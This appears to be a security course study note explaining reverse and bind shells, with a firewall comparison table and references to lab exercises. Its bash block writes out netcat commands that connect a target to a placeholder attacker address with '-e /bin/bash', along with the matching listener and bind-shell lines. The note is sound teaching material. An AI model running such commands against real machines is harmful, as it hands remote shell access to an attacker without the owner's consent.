# Reverse Shell

> [!NOTE]
> **TLDR**
> A reverse [shell](https://en.wikipedia.org/wiki/Shell_(computing)) is a way of getting a backdoor login, or pulling command execution out of a machine, when you can't just connect to it directly — the **target** dials back out to the attacker, rather than the attacker connecting in.

## Why it's useful to an attacker

If an attacker finds a way to make a target execute arbitrary commands — for example, through a vulnerable web form — they can use that one-shot execution to set up a reverse shell, and from then on interact with the machine's command line directly and repeatedly, instead of re-exploiting the same vulnerability every time.

## Reverse shell vs. bind shell

These are opposite directions of the same idea, and which one works depends on the target's firewall:

| | Who listens | Who connects | When it works |
|---|---|---|---|
| **Reverse shell** | Attacker (or a jump host) | Target dials out | Target's *outbound* traffic to your chosen port isn't blocked |
| **Bind shell** | Target | Attacker connects in | Target already has an *inbound* port you can reach (or the target's firewall only restricts inbound, not outbound) |

[[Lab 01 - Linux Command Line and Living off the Land]] demonstrates exactly this trade-off: a target firewall permitting only inbound port 22 causes a plain reverse shell on another port to silently fail (`Connection timed out`), while a bind shell on an already-permitted port succeeds.

```bash
# Reverse shell — attacker listens, target connects out:
nc -lvnp <port>                          # attacker side
nc <attacker-ip> <port> -e /bin/bash     # target side

# Bind shell — target listens, attacker connects in:
nc -lvnp <port> -e /bin/bash             # target side
nc <target-ip> <port>                    # attacker side
```

`-e` goes on whichever side is actually running the shell. Note: `ncat` (from nmap) supports `-e`; the plain OpenBSD `nc` does not. See [[netcat]] for tool details.

## See also

- [[netcat]] · [[Jump Host]] · [[Living off the Land]] · [[Lateral Movement]]
- [[How to Set Up a Reverse or Bind Shell]]
- Labs: [[Lab 01 - Linux Command Line and Living off the Land]] · [[Lab 03 - Web App, SQL Injection and Reverse Shell]]
